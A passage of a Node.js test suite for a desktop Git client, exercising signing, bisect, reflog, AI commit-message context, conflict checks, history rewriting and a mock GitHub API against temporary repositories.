  assert.match(await sh('git', ['-C', sig, 'cat-file', 'tag', 'v-signed']), /BEGIN SSH SIGNATURE/);
  await ops.setSigningConfig(sig, { signTags: true }, false);
  await ops.createTag(sig, 'v-light', info.sha, '');
  assert.equal((await sh('git', ['-C', sig, 'cat-file', '-t', 'v-light'])).trim(), 'commit');
  await ops.setSigningConfig(sig, { key: path.join(tmp, 'nope.pub') }, false);
  write(sig, 's.txt', 'three\n');
  await ops.stageAll(sig);
  await assert.rejects(ops.commit(sig, 'Bad key', false, false, true), /could not be signed/);
  // "global" writes the user's global config (here a temp file)
  const globalCfg = path.join(tmp, 'gitconfig');
  process.env.GIT_CONFIG_GLOBAL = globalCfg;
  await ops.setSigningConfig(sig, { signCommits: true, format: 'ssh' }, true);
  assert.match(read(tmp, 'gitconfig'), /gpgsign = true/);
  process.env.GIT_CONFIG_GLOBAL = NO_CONFIG;
  // os.homedir() reads USERPROFILE on Windows.
  const home = { HOME: process.env.HOME, USERPROFILE: process.env.USERPROFILE };
  process.env.HOME = process.env.USERPROFILE = tmp;
  fs.mkdirSync(path.join(tmp, '.ssh'));
  fs.copyFileSync(path.join(tmp, 'sshkey.pub'), path.join(tmp, '.ssh', 'id_test.pub'));
  assert.deepEqual(await ops.signingKeys(sig, 'ssh'), [
    { id: path.join(tmp, '.ssh', 'id_test.pub'), label: 'id_test.pub (test@example.com)' },
  ]);
  for (const [k, v] of Object.entries(home)) {
    if (v === undefined) delete process.env[k];
    else process.env[k] = v;
  }
  // GPG, in a private GNUPGHOME. Git for Windows' gpg is an MSYS program that reads a
  // Windows path there as a relative one, so this part runs on macOS and Linux.
  if (!posix) return;
  const gnupg = path.join(tmp, 'gnupg');
  fs.mkdirSync(gnupg, { mode: 0o700 });
  process.env.GNUPGHOME = gnupg;
  try {
    await sh('gpg', [
      '--batch',
      '--passphrase',
      '',
      '--quick-gen-key',
      'Test User <test@example.com>',
      'ed25519',
      'sign',
      '1y',
    ]);
    const keys = await ops.signingKeys(sig, 'openpgp');
    assert.equal(keys.length, 1);
    assert.match(keys[0].label, /^Test User <test@example.com> \([0-9A-F]{16}\)$/);
    await ops.setSigningConfig(sig, { format: 'openpgp', key: keys[0].id }, false);
    await ops.commit(sig, 'GPG signed', false, false, true);
    info = await ops.commitInfo(sig, (await ops.log(sig))[0].sha);
    assert.deepEqual(
      [info.signature.type, info.signature.valid, info.signature.key, info.signature.trust],
      ['gpg', true, keys[0].id, 'ultimate'],
    );
    assert.match(await ops.publicKey(sig), /BEGIN PGP PUBLIC KEY BLOCK/);
    const generated = await ops.gpgGenerateKey(sig, 'a passphrase');
    assert.match(generated.label, /^Test User <test@example.com> \([0-9A-F]{16}\)$/);
    assert.notEqual(generated.id, keys[0].id);
    assert.equal((await ops.signingKeys(sig, 'openpgp')).length, 2);
    const listed = await sh('gpg', ['--list-secret-keys', '--with-colons', generated.id]);
    assert.match(listed, /^sec:u:4096:1:/m);
  } finally {
    await sh('gpgconf', ['--kill', 'gpg-agent']).catch(() => {});
    delete process.env.GNUPGHOME;
  }
});

test('bisect: start from a good and a bad commit, mark until the first bad one, skip, reset back to the branch', async () => {
  const r = path.join(tmp, 'bisect');
  await init(r);
  const t = await toplevel(r);
  const g = (...a) => require('node:child_process').execFileSync('git', a, { cwd: t, encoding: 'utf8' }).trim();
  const shas = [];
  for (let i = 1; i <= 8; i++) {
    write(t, 'n.txt', `${i}\n`);
    await commitAll(t, `c${i}`);
    shas.push(g('rev-parse', 'HEAD'));
  }
  const branch = g('branch', '--show-current');
  assert.equal(await ops.bisectState(t), null);
  assert.equal((await ops.status(t)).bisecting, false);
  // The bug came in with c6: a commit is bad when n.txt holds 6 or more.
  write(t, 'n.txt', 'local\n');
  await assert.rejects(ops.bisectStart(t, shas[7], shas[0]), /Commit or stash your changes first/);
  g('checkout', '--', 'n.txt');
  await ops.bisectStart(t, shas[7], shas[0]);
  assert.equal((await ops.status(t)).bisecting, true);
  let state = await ops.bisectState(t);
  assert.equal(state.original, branch);
  assert.equal(state.bad, shas[7]);
  assert.deepEqual(state.good, [shas[0]]);
  assert.ok(state.steps >= 2 && state.steps <= 4, `steps ${state.steps}`);
  for (let i = 0; i < 10 && !state.first; i++) {
    await ops.bisectMark(t, Number(read(t, 'n.txt')) >= 6 ? 'bad' : 'good');
    state = await ops.bisectState(t);
  }
  assert.equal(state.first, shas[5]);
  await ops.bisectReset(t);
  assert.equal(await ops.bisectState(t), null);
  assert.equal(g('branch', '--show-current'), branch);

  // Only skipped commits left: the first bad commit is one of them.
  await ops.bisectStart(t, shas[2], shas[0]);
  await ops.bisectMark(t, 'skip');
  state = await ops.bisectState(t);
  assert.deepEqual(new Set(state.candidates), new Set([shas[1], shas[2]]));
  // A commit other than the one checked out.
  await ops.bisectMark(t, 'good', shas[1]);
  assert.equal((await ops.bisectState(t)).first, shas[2]);
  await assert.rejects(ops.bisectMark(t, 'maybe'), /Unknown verdict/);
  await ops.bisectReset(t);
});

test('lineHistory: the commits that changed some lines, through a rename, numbered as in the working copy or a commit', async () => {
  const r = path.join(tmp, 'line-history');
  await init(r);
  const t = await toplevel(r);
  const g = (...a) => require('node:child_process').execFileSync('git', a, { cwd: t, encoding: 'utf8' }).trim();
  write(t, 'a.txt', 'one\ntwo\nthree\nfour\n');
  await commitAll(t, 'Add a');
  const first = g('rev-parse', 'HEAD');
  write(t, 'a.txt', 'one\nTWO\nthree\nfour\n');
  await commitAll(t, 'Shout two');
  const second = g('rev-parse', 'HEAD');
  write(t, 'a.txt', 'one\nTWO\nthree\nFOUR\n');
  await commitAll(t, 'Shout four');
  g('mv', 'a.txt', 'b.txt');
  g('commit', '-qm', 'Rename');

  const two = await ops.lineHistory(t, 'b.txt', 2, 2);
  assert.deepEqual(
    two.map((c) => [c.sha, c.subject, c.path]),
    [
      [second, 'Shout two', 'a.txt'],
      [first, 'Add a', 'a.txt'],
    ],
  );
  assert.match(two[0].patch, /^-two$/m);
  assert.match(two[0].patch, /^\+TWO$/m);
  assert.doesNotMatch(two[0].patch, /FOUR/);
  // At a commit: its own line numbers.
  assert.deepEqual(
    (await ops.lineHistory(t, 'a.txt', 2, 2, first)).map((c) => c.sha),
    [first],
  );
  // Uncommitted lines above shift the numbers; new lines alone have no history.
  write(t, 'b.txt', 'zero\nhalf\none\nTWO\nthree\nFOUR\n');
  assert.deepEqual(
    (await ops.lineHistory(t, 'b.txt', 4, 4)).map((c) => c.sha),
    [second, first],
  );
  assert.deepEqual(
    (await ops.lineHistory(t, 'b.txt', 1, 4)).map((c) => c.sha),
    [second, first],
  );
  await assert.rejects(ops.lineHistory(t, 'b.txt', 1, 2), /aren’t committed yet/);
  await assert.rejects(ops.lineHistory(t, 'b.txt', 3, 2), /Invalid lines/);
});

test("reflog: where HEAD and a branch pointed, newest first, with git's note; a commit on no ref is lost; a branch name is checked", async () => {
  const r = path.join(tmp, 'reflog');
  await init(r);
  const t = await toplevel(r);
  const g = (...a) => require('node:child_process').execFileSync('git', a, { cwd: t, encoding: 'utf8' }).trim();
  write(t, 'a.txt', '1\n');
  g('add', 'a.txt');
  g('commit', '-qm', 'One');
  const main = g('branch', '--show-current');
  g('switch', '-qc', 'side');
  write(t, 'a.txt', '2\n');
  g('commit', '-qam', 'Side work');
  const side = g('rev-parse', 'HEAD');
  g('switch', '-q', main);
  g('branch', '-qD', 'side');
  const head = await ops.reflog(t);
  assert.deepEqual(
    head.map((e) => [e.selector, e.action.replace(/ \(initial\)/, ''), e.lost]),
    [
      ['HEAD@{0}', `checkout: moving from side to ${main}`, false],
      ['HEAD@{1}', 'commit: Side work', true],
      ['HEAD@{2}', `checkout: moving from ${main} to side`, false],
      ['HEAD@{3}', 'commit: One', false],
    ],
  );
  assert.equal(head[1].sha, side);
  assert.equal(head[1].subject, 'Side work');
  assert.ok(head[0].time > 1_600_000_000);
  assert.equal((await ops.reflog(t, '', 2)).length, 2);
  const branch = await ops.reflog(t, main);
  assert.deepEqual(
    branch.map((e) => e.selector),
    [`${main}@{0}`],
  );
  assert.deepEqual(await ops.reflog(t, 'no-such-branch'), []);
  await assert.rejects(ops.reflog(t, '--all'), /Invalid name/);
});

test('Copy context for AI chat: branch, recent commits, counts, new files by name (grouped when many), staged and unstaged diff, a fence longer than any in the diff, cut at the limit', async () => {
  const r = path.join(tmp, 'llm-context');
  await init(r);
  const t = await toplevel(r);
  const g = (...a) => require('node:child_process').execFileSync('git', a, { cwd: t, encoding: 'utf8' });
  write(t, 'empty.txt', 'x\n');
  g('add', 'empty.txt');
  const first = await ops.llmContext(t);
  assert.match(first, /no commits yet/);
  assert.match(first, /1 staged, 0 unstaged, 0 untracked/);
  assert.match(first, /\+x/);
  g('commit', '-qm', 'First commit');
  write(t, 'doc.md', 'a\n');
  g('add', 'doc.md');
  g('commit', '-qm', 'Add doc');
  write(t, 'doc.md', 'a\n```js\ncode\n```\n');
  write(t, 'empty.txt', 'y\n');
  g('add', 'empty.txt');
  write(t, 'secret.env', 'TOKEN=abc\n');
  const ctx = await ops.llmContext(t);
  assert.match(ctx, new RegExp(`^# ${path.basename(t)}\n\nBranch: \\S+ \\(not pushed\\)`));
  assert.match(ctx, /## Recent commits\n\n- [0-9a-f]+ Add doc \(.+, \d{4}-\d\d-\d\d\)\n- [0-9a-f]+ First commit/);
  assert.match(ctx, /1 staged, 1 unstaged, 1 untracked/);
  assert.match(ctx, /- secret\.env\n/);
  assert.doesNotMatch(ctx, /TOKEN=abc/);
  assert.match(ctx, /\n````diff\n[\s\S]*\+```js[\s\S]*\+y\n````\n$/);
  fs.mkdirSync(path.join(t, 'gen'));
  for (let i = 0; i < 40; i++) write(t, `gen/f${i}.txt`, `${i}\n`);
  const many = await ops.llmContext(t, 50);
  assert.match(many, /- gen\/ \(40 files\)\n- secret\.env\n/);
  assert.match(many, /… cut at 50 of \d+ characters/);
});

test('AI context: staged diff (amend adds the commit being amended), branch, last main-branch messages overall and by the author; stash diff with untracked files; prompt filling cuts long diffs; <subject>/<details> parsing with a plain-text fallback', async () => {
  {
    // AI commit message context: staged diff (or HEAD's change when amending), branch, recent messages
    const r = path.join(tmp, 'ai');
    await init(r);
    const t = await toplevel(r);
    const g = (...a) =>
      new Promise((res, rej) =>
        require('node:child_process').execFile('git', a, { cwd: t }, (e, o) => (e ? rej(e) : res(o))),
      );
    await g('config', 'user.email', 'test@example.com');
    write(t, 'one.txt', 'one\n');
    await g('add', 'one.txt');
    await g('commit', '-qm', 'feat: one');
    write(t, 'two.txt', 'two\n');
    await g('add', 'two.txt');
    await g('commit', '-qm', 'fix: two', '--author', 'Other <other@example.com>');
    write(t, 'three.txt', 'hello\n');
    await g('add', 'three.txt');
    const ctx = await ops.aiCommitContext(t);
    assert.match(ctx.diff, /\+hello/);
    assert.doesNotMatch(ctx.diff, /two/);
    assert.equal(ctx.branch, (await g('branch', '--show-current')).trim());
    assert.deepEqual(ctx.repoMessages, ['fix: two', 'feat: one']);
    assert.deepEqual(ctx.authorMessages, ['feat: one']);
    const amendCtx = await ops.aiCommitContext(t, true);
    assert.match(amendCtx.diff, /\+two/);
    assert.match(amendCtx.diff, /\+hello/);
    write(t, 'four.txt', 'new\n');
    assert.match((await ops.aiStashContext(t)).diff, /\+hello[\s\S]*Untracked files:\nfour\.txt/);

    const ai = require(APP + '/electron/ai.js');
    const { prompt, truncated } = ai.fill(
      'A {{diff}} B {{branch}} C {{missing}}',
      { diff: 'x'.repeat(50000), branch: 'main' },
      1000,
    );
    assert.ok(truncated && prompt.includes('diff truncated') && prompt.includes('B main C ') && prompt.length < 10000);
    assert.equal(
      ai.fill('{{diff}}', { diff: 'has {{branch}} inside', branch: 'b' }, 1000).prompt,
      'has {{branch}} inside',
    );
    assert.deepEqual(ai.parse('Sure!\n<subject> feat: x </subject>\n<details>\nWhy.\n</details>'), {
      summary: 'feat: x',
      body: 'Why.',
    });
    assert.deepEqual(ai.parse('fix: y\n\nbecause'), { summary: 'fix: y', body: 'because' });
    assert.deepEqual(ai.parse('<subject>Add stash</subject>'), { summary: 'Add stash', body: '' });
  }
});

test('conflict warnings: base branch from the reflog or %(is-base), rules include/exclude, merge-tree reports conflicting files without touching the working tree, ahead/behind; auto-prune on/off; log limit 0 loads all commits', async () => {
  {
    // Conflict warnings: base branch from the reflog, from %(is-base), rules
    const t = path.join(tmp, 'cp');
    const o = path.join(tmp, 'cp-origin');
    const run = (cwd, ...a) =>
      new Promise((res, rej) =>
        require('node:child_process').execFile('git', a, { cwd }, (e, out) => (e ? rej(e) : res(out))),
      );
    fs.mkdirSync(o);
    await run(o, 'init', '-q', '-b', 'main');
    write(o, 'f.txt', 'a\nb\nc\n');
    write(o, 'g.txt', '1\n');
    await run(o, 'add', '.');
    await run(o, 'commit', '-qm', 'init');
    await run(tmp, 'clone', '-q', o, t);
    await run(t, 'switch', '-qc', 'feature', 'origin/main');
    write(t, 'f.txt', 'a\nOURS\nc\n');
    await run(t, 'commit', '-qam', 'ours');
    let cc = await ops.conflictCheck(t, []);
    assert.equal(cc.branch, 'feature');
    assert.equal(cc.base.name, 'origin/main');
    assert.equal(cc.base.source, 'reflog');
    assert.equal(cc.base.remote, 'origin');
    assert.deepEqual(cc.conflicts, []);
    assert.equal(cc.ahead, 1);
    assert.equal(cc.behind, 0);
    write(o, 'f.txt', 'a\nTHEIRS\nc\n');
    write(o, 'g.txt', '2\n');
    await run(o, 'commit', '-qam', 'theirs');
    await run(t, 'fetch', '-q');
    cc = await ops.conflictCheck(t, []);
    assert.deepEqual(cc.conflicts, ['f.txt']);
    assert.equal(cc.behind, 1);
    assert.equal((await ops.status(t)).unstaged.length, 0, 'merge-tree leaves the working tree alone');
    // a reset makes the reflog untrustworthy; %(is-base) still finds origin/main (never origin/HEAD)
    await run(t, 'reset', '-q', '--soft', 'HEAD~1');
    await run(t, 'commit', '-qm', 'ours again');
    cc = await ops.conflictCheck(t, []);
    assert.equal(cc.base.name, 'origin/main');
    assert.notEqual(cc.base.source, 'reflog');
    // rules: an excluded remote leaves nothing to compare against
    assert.equal((await ops.conflictCheck(t, ['!origin/**'])).base, null);
    assert.equal((await ops.conflictCheck(t, ['origin/ma*'])).base.name, 'origin/main');
    await assert.rejects(() => ops.conflictCheck(t, ['bad\nrule']), /Invalid base branch rule/);
    // local branches through an explicit rule
    await run(t, 'branch', 'develop', 'origin/main');
    assert.equal((await ops.conflictCheck(t, ['refs/heads/develop'])).base.name, 'develop');
    // every branch is covered: main is compared with its upstream (a pull that would conflict)
    write(t, 'g.txt', 'local\n');
    await run(t, 'stash', '-q');
    await run(t, 'switch', '-q', 'main');
    write(t, 'g.txt', 'mine\n');
    await run(t, 'commit', '-qam', 'local g');
    cc = await ops.conflictCheck(t, []);
    assert.equal(cc.base.name, 'origin/main');
    assert.equal(cc.base.source, 'upstream');
    assert.deepEqual(cc.conflicts, ['g.txt']);
    // a repository without remotes uses its local branches
    await run(o, 'switch', '-qc', 'topic');
    write(o, 'g.txt', 'topic\n');
    await run(o, 'commit', '-qam', 'topic g');
    cc = await ops.conflictCheck(o, []);
    assert.equal(cc.base.name, 'main');
    assert.deepEqual(cc.conflicts, []);
    await run(o, 'switch', '-q', 'main');
    assert.equal((await ops.conflictCheck(o, [])).base, null, 'local main without an upstream has no target');
    await run(t, 'switch', '-q', '--detach');
    assert.equal((await ops.conflictCheck(t, [])).branch, null);
    // Auto-Prune: fetch drops remote branches deleted on the remote only when on
    await run(o, 'branch', 'gone');
    await run(t, 'fetch', '-q');
    await run(o, 'branch', '-D', 'gone');
    setOptions({ prune: false });
    await ops.fetch(t);
    assert.ok((await ops.refs(t)).remote.some((r) => r.name === 'origin/gone'));
    setOptions({ prune: true });
    await ops.fetch(t);
    assert.ok(!(await ops.refs(t)).remote.some((r) => r.name === 'origin/gone'));
    // fetch goes remote by remote and reports which failed (skipFetchAll is skipped)
    await run(t, 'remote', 'add', 'broken', path.join(tmp, 'missing.git'));
    await run(t, 'remote', 'add', 'skipped', path.join(tmp, 'missing.git'));
    await run(t, 'config', 'remote.skipped.skipFetchAll', 'true');
    let fr = await ops.fetch(t, true);
    assert.deepEqual(fr.fetched, ['origin']);
    assert.deepEqual(
      fr.failed.map((f) => f.remote),
      ['broken'],
    );
    assert.ok(fr.failed[0].error.length > 0);
    await run(t, 'remote', 'remove', 'broken');
    await run(t, 'remote', 'remove', 'skipped');
    fr = await ops.fetch(t);
    assert.deepEqual(fr, { fetched: ['origin'], failed: [] });
    // Show All Commits: limit 0 loads every commit
    assert.equal((await ops.log(t, 1)).length, 1);
    const stashIndexes = (await run(t, 'log', '-g', '--format=%P', 'refs/stash'))
      .split('\n')
      .map((l) => l.split(' ')[1])
      .filter(Boolean);
    assert.equal(
      (await ops.log(t, 0)).length,
      Number((await run(t, 'rev-list', '--exclude=refs/stash', '--all', ...stashIndexes, '--count')).trim()),
    );
  }
});

test('the bundled git is found in vendor/git once fetched', (t) => {
  const vendor = path.join(APP, 'vendor', 'git', `${process.platform}-${process.arch}`);
  if (!fs.existsSync(vendor)) return t.skip('no vendor/git for this platform (npm run fetch-git)');
  assert.equal(bundledGit()?.dir, vendor);
});

test("the bundled git also reads the system config of the terminal's git (a credential helper there keeps working), its includes once", async (t) => {
  // Git Octa links the terminal git's system config only on macOS and Linux, and the stand-in git is a shell script.
  if (!posix) return t.skip('macOS and Linux only');
  const b = bundledGit();
  if (!b) return t.skip('no vendor/git for this platform (npm run fetch-git)');
  const dir = fs.mkdtempSync(path.join(tmp, 'syscfg-'));
  write(dir, 'included.gitconfig', '[octa]\n\ttest = included\n');
  write(
    dir,
    'system.gitconfig',
    `[credential]\n\thelper = octa-test-helper\n[include]\n\tpath = ${path.join(dir, 'included.gitconfig')}\n`,
  );
  const bin = path.join(dir, 'bin');
  fs.mkdirSync(bin);
  const real = (await sh('sh', ['-c', 'command -v git'])).trim();
  write(bin, 'git', `#!/bin/sh\nGIT_CONFIG_SYSTEM=${path.join(dir, 'system.gitconfig')} exec ${real} "$@"\n`);
  fs.chmodSync(path.join(bin, 'git'), 0o755);
  const saved = { PATH: process.env.PATH, NOSYSTEM: process.env.GIT_CONFIG_NOSYSTEM, system: b.env.GIT_CONFIG_SYSTEM };
  try {
    process.env.PATH = `${bin}${path.delimiter}${process.env.PATH}`;
    delete process.env.GIT_CONFIG_NOSYSTEM;
    await linkSystemConfig(dir);
    assert.equal(b.env.GIT_CONFIG_SYSTEM, path.join(dir, 'bundled-git.gitconfig'));
    const cfg = (...a) =>
      sh(b.bin, ['config', '--system', '--includes', ...a], b.env).then((o) => o.trim().split('\n'));
    assert.deepEqual(await cfg('--get-all', 'credential.helper'), ['manager', 'octa-test-helper']);
    assert.deepEqual(await cfg('--get-all', 'octa.test'), ['included']);
  } finally {
    process.env.PATH = saved.PATH;
    if (saved.NOSYSTEM !== undefined) process.env.GIT_CONFIG_NOSYSTEM = saved.NOSYSTEM;
    b.env.GIT_CONFIG_SYSTEM = saved.system;
  }
});

test('git executable: other installs are found with their versions, a chosen binary runs every command, versions compare numerically', async () => {
  {
    const exe = path.join(tmp, 'git-exe');
    await init(exe);
    // Preferences > Experimental > Git Executable: every command goes through the chosen binary.
    // The stand-in git is a shell script, which Windows won't run.
    if (posix) {
      const bin = path.join(tmp, 'bin');
      fs.mkdirSync(bin);
      const log = path.join(tmp, 'git-calls.log');
      const wrapper = path.join(bin, 'git');
      const real = (await findGits())[0].path;
      fs.writeFileSync(wrapper, `#!/bin/sh\n${SH_CMD}echo "$cmd" >> '${log}'\nexec '${real}' "$@"\n`, { mode: 0o755 });
      assert.ok(
        (await findGits(wrapper)).some((g) => g.path === wrapper && /^\d+\.\d+/.test(g.version)),
        'custom git listed with its version',
      );
      assert.equal(await gitVersion(path.join(tmp, 'nope')), null);
      setGitPath(wrapper);
      await ops.status(exe);
      setGitPath(GIT_MODE);
      assert.match(fs.readFileSync(log, 'utf8'), /^status$/m);
      const before = fs.readFileSync(log, 'utf8');
      await ops.status(exe);
      assert.equal(fs.readFileSync(log, 'utf8'), before, 'back on the git under test');
    }
    assert.ok(
      versionAtLeast('2.56.0', '2.38.0') &&
        versionAtLeast('2.38.0', '2.38.0') &&
        !versionAtLeast('2.37.9', '2.38.0') &&
        versionAtLeast('2.40.0.windows.1', '2.38.0'),
    );
  }
});

test('reword any commit on the branch: later commits replayed with the same trees, local changes kept; HEAD amended; root and other branches refused', async () => {
  {
    const rw = path.join(tmp, 'reword');
    await init(rw);
    const g = (...a) =>
      new Promise((res, rej) =>
        require('node:child_process').execFile('git', a, { cwd: rw }, (e, o) => (e ? rej(e) : res(o.trim()))),
      );
    for (const n of [1, 2, 3]) {
      write(rw, 'f.txt', `v${n}\n`);
      await ops.stage(rw, ['f.txt']);
      await ops.commit(rw, `c${n}`);
    }
    const [c3, c2, c1] = (await g('rev-list', 'HEAD')).split('\n');
    write(rw, 'f.txt', 'dirty\n');
    const tree = await g('rev-parse', 'HEAD^{tree}');
    const n2 = await ops.rewordCommit(rw, c2, 'c2 reworded\n\nwith a body');
    assert.equal(await g('log', '--format=%B', '-1', n2), 'c2 reworded\n\nwith a body');
    assert.equal(await g('log', '--format=%s', 'HEAD'), 'c3\nc2 reworded\nc1');
    assert.equal(await g('rev-parse', 'HEAD~2'), c1);
    assert.equal(await g('rev-parse', 'HEAD^{tree}'), tree);
    assert.equal(fs.readFileSync(path.join(rw, 'f.txt'), 'utf8'), 'dirty\n');
    const n3 = await ops.rewordCommit(rw, await g('rev-parse', 'HEAD'), 'c3 reworded');
    assert.equal(n3, await g('rev-parse', 'HEAD'));
    assert.notEqual(n3, c3);
    await assert.rejects(() => ops.rewordCommit(rw, c1, 'root'), /first commit/);
    await g('checkout', '--', 'f.txt');
    await g('switch', '-q', '-c', 'side', c1);
    await assert.rejects(() => ops.rewordCommit(rw, n2, 'x'), /checked-out branch/);
  }
});

test('regroup: hunks and whole files regrouped into new commits (any order), later commits replayed with the same tree, local changes kept; stale or incomplete plans refused', async () => {
  {
    const rc = path.join(tmp, 'regroup');
    await init(rc);
    const g = (...a) =>
      new Promise((res, rej) =>
        require('node:child_process').execFile('git', a, { cwd: rc }, (e, o) => (e ? rej(e) : res(o.trim()))),
      );
    const lines = (edit) => Array.from({ length: 30 }, (_, i) => edit[i + 1] ?? `line ${i + 1}`).join('\n') + '\n';
    write(rc, 'a.txt', lines({}));
    write(rc, 'b.txt', 'b\n');
    write(rc, 'gone.txt', 'bye\n');
    await ops.stage(rc, ['a.txt', 'b.txt', 'gone.txt']);
    await ops.commit(rc, 'base');
    write(rc, 'a.txt', lines({ 2: 'two', 28: 'twenty-eight' }));
    write(rc, 'c.txt', 'new\n');
    fs.rmSync(path.join(rc, 'gone.txt'));
    await ops.stage(rc, ['a.txt', 'c.txt', 'gone.txt']);
    await ops.commit(rc, 'mixed bag');
    write(rc, 'b.txt', 'b changed\n');
    await ops.stage(rc, ['b.txt']);
    await ops.commit(rc, 'tweak b');
    write(rc, 'd.txt', 'later\n');
    await ops.stage(rc, ['d.txt']);
    await ops.commit(rc, 'later commit\n\nwith body');
    const [later, newest, oldest] = (await g('rev-list', 'HEAD')).split('\n');
    write(rc, 'a.txt', lines({ 2: 'two', 15: 'local edit', 28: 'twenty-eight' }));
    const headTree = await g('rev-parse', 'HEAD^{tree}');

    const plan = await ops.regroupPlan(rc, newest, oldest);
    const byText = (re) => plan.units.find((u) => re.test(u.text)).id;
    assert.equal(plan.units.length, 5, 'two hunks of a.txt, c.txt added, gone.txt deleted, b.txt');
    assert.deepEqual(plan.messages, ['mixed bag', 'tweak b']);
    const [h2, h28, add, del, b] = [
      byText(/^\+two$/m),
      byText(/twenty-eight/),
      byText(/new file mode/),
      byText(/deleted file mode/),
      byText(/b changed/),
    ];
    // Hunks applied out of file order still land exactly.
    const commits = [
      { message: 'feat: the later hunk and a new file', units: [h28, add] },
      { message: 'fix: b', units: [b, del] },
      { message: 'feat: the early hunk\n\nwith a body', units: [h2] },
    ];
    await assert.rejects(() => ops.regroupApply(rc, { head: oldest, newest, oldest, commits }), /branch changed/);
    await assert.rejects(
      () => ops.regroupApply(rc, { head: plan.head, newest, oldest, commits: commits.slice(1) }),
      /not in any commit/,
    );
    const tip = await ops.regroupApply(rc, { head: plan.head, newest, oldest, commits });
    assert.equal(tip, await g('rev-parse', 'HEAD'));
    assert.equal(await g('rev-parse', 'HEAD^{tree}'), headTree);
    assert.equal(
      await g('log', '--format=%s', 'HEAD'),
      'later commit\nfeat: the early hunk\nfix: b\nfeat: the later hunk and a new file\nbase',
    );
    assert.equal(await g('log', '-1', '--format=%B', 'HEAD'), 'later commit\n\nwith body');
    assert.notEqual(tip, later);
    assert.equal(await g('show', 'HEAD~3:a.txt'), lines({ 28: 'twenty-eight' }).trim());
    assert.equal(
      fs.readFileSync(path.join(rc, 'a.txt'), 'utf8'),
      lines({ 2: 'two', 15: 'local edit', 28: 'twenty-eight' }),
    );
    assert.match(await g('status', '--porcelain'), /^ ?M a\.txt$/);
    const root = await g('rev-parse', 'HEAD~4');
    await assert.rejects(() => ops.regroupPlan(rc, root, root), /first commit/);
  }
});

test('graph: commit-date order, a stash shows through its index commit even when its base was amended away; columns and edges', async () => {
  {
    // The graph layout: commit-date order, stashes walked
    // through their index commits, columns kept until a parent is reached.
    const gr = path.join(tmp, 'graph');
    await init(gr);
    const g = (...a) =>
      new Promise((res, rej) =>
        require('node:child_process').execFile('git', a, { cwd: gr }, (e, out) => (e ? rej(e) : res(out.trim()))),
      );
    let when = 1700000000;
    const commitAt = async (m) => {
      when += 60;
      write(gr, 'f.txt', `${m}\n`);
      await g('add', '-A');
      await new Promise((res, rej) =>
        require('node:child_process').execFile(
          'git',
          ['commit', '-qm', m],
          {
            cwd: gr,
            env: { ...process.env, GIT_AUTHOR_DATE: `@${when} +0000`, GIT_COMMITTER_DATE: `@${when} +0000` },
          },
          (e) => (e ? rej(e) : res()),
        ),
      );
    };
    await commitAt('root');
    const main = await g('symbolic-ref', '--short', 'HEAD');
    await g('switch', '-qc', 'side');
    await commitAt('side 1');
    await g('switch', '-q', main);
    await commitAt('main 1');
    await g('switch', '-q', 'side');
    await commitAt('side 2');
    // a stash on a commit that is then amended away
    await commitAt('to amend');
    write(gr, 'f.txt', 'stashed\n');
    await g('stash', '-q');
    const oldBase = await g('rev-parse', 'HEAD');
    await g('commit', '-q', '--amend', '-m', 'amended');
    const log = await ops.log(gr);
    assert.deepEqual(log.map((c) => c.subject).slice(0, 3), [
      'amended',
      `index on side: ${oldBase.slice(0, 7)} to amend`,
      'to amend',
    ]);
    const [stash] = await ops.stashes(gr);
    assert.equal(stash.index, log[1].sha);
    assert.ok(log[1].stashIndex);
    assert.equal(log[2].sha, oldBase);
    const rows = withStashes(log, [stash]);
    assert.equal(rows[1].sha, stash.sha);
    assert.deepEqual(rows[1].parents, [oldBase]);
    assert.ok(!rows.some((c) => c.stashIndex));
    const { rows: lay } = layoutGraph(rows);
    const col = (m) => lay[rows.findIndex((c) => c.subject === m)].col;
    // amended (0) and the stash (1) both lead to side 2: the stash's column
    // runs to the old base, which then joins side 2's column
    assert.deepEqual(
      ['amended', stash.name, 'to amend', 'side 2', 'main 1', 'side 1', 'root'].map(col),
      [0, 1, 1, 0, 1, 0, 0],
    );
    const at = (m) => lay[rows.findIndex((c) => c.subject === m)];
    assert.ok(at(stash.name).edges.get(1).start.dashed && at('to amend').edges.get(1).end.dashed);
    assert.ok(!at('to amend').edges.get(1).start.dashed && at('side 2').edges.get(1).end);
    // main 1 is a second tip: its line stays in column 1 down to root and joins it there
    assert.ok(at('side 1').edges.get(1).pass && at('root').edges.get(1).end && !at('root').edges.get(1).end.dashed);
  }
});

test("github: pull requests and issues per repository, paging, errors per repository, default filters and query syntax; pull request details, comment, merge, create with reviewers and labels, templates, only the repository's own GitHub remotes; Connect to GitHub in the browser (PKCE redirect back to the app, forged state refused, denied, cancelled) or with a device code", async () => {
  {
    // GitHub pull requests and issues against a mock API: GitHub remotes
    // (one per repository), paging, a private repository's error, and
    // the default filters.
    const { defaultPullRequestFilters, defaultIssueFilters, matches, parseQuery, issueBranchName } = await import(
      pathToFileURL(APP + '/src/hosting.js').href
    );
    const pr = (number, author, extra = {}) => ({
      number,
      title: `PR ${number}`,
      html_url: `https://github.com/ada/demo/pull/${number}`,
      user: { login: author },
      assignees: [],
      requested_reviewers: [],
      labels: [],
      draft: false,
      head: {
        ref: `branch-${number}`,
        sha: 'a'.repeat(40),
        repo: { full_name: 'ada/demo', owner: { login: 'ada' }, clone_url: 'https://github.com/ada/demo.git' },
      },
      base: { ref: 'main', repo: { full_name: 'ada/demo' } },
      ...extra,
    });
    const seen = [];
    const writes = [];
    const crypto = await import('node:crypto');
    let oauthChallenge = null;
    const server = (await import('node:http')).createServer(async (req, res) => {
      seen.push(`${req.headers.authorization} ${req.url}`);
      let raw = '';
      for await (const chunk of req) raw += chunk;
      const json = (status, body, headers = {}) => {
        res.writeHead(status, { 'content-type': 'application/json', ...headers });
        res.end(JSON.stringify(body));
      };
      if (req.method !== 'GET') {
        writes.push({ method: req.method, url: req.url, body: raw ? JSON.parse(raw) : null });
        if (req.url === '/repos/ada/demo/issues/2/comments')
          return json(201, {
            id: 7,
            user: { login: 'ada' },
            body: JSON.parse(raw).body,
            created_at: '2026-01-02T00:00:00Z',
          });
        if (req.url === '/repos/ada/demo/pulls/2/merge') return json(200, { merged: true });
        if (req.url === '/repos/ada/demo/pulls')
          return json(201, { number: 9, html_url: 'https://github.com/ada/demo/pull/9' });
        if (req.url === '/repos/ada/demo/pulls/9/requested_reviewers')
          return json(422, {
            message: 'Validation Failed',
            errors: ['Review cannot be requested from pull request author.'],
          });
        if (req.url === '/repos/ada/demo/issues/9') return json(200, {});
